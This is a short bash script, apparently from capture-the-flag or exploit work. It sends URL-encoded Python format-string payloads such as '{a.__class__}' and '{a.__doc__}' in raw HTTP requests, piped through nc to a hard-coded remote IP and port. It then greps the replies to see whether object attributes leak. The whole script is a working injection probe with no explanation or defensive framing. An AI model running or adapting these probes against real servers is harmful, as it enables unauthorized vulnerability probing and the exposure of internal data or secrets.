#!/bin/bash
echo "Testing format string object access:"
# Test if we can access attributes via format string
tests=(
    "a.__class__"
    "a.__doc__"
    "a.upper"
    "a[0]"
)

for t in "${tests[@]}"; do
    encoded=$(python3 -c "import urllib.parse; print(urllib.parse.quote('{$t}'))")
    echo -n "Testing {$t}: "
    printf "GET /?${encoded}=test HTTP/1.0\r\nHost: x\r\n\r\n" | timeout 15 nc 45.56.66.96 7789 2>/dev/null | grep -o 'a="[^"]*"' | head -1
    sleep 2
done
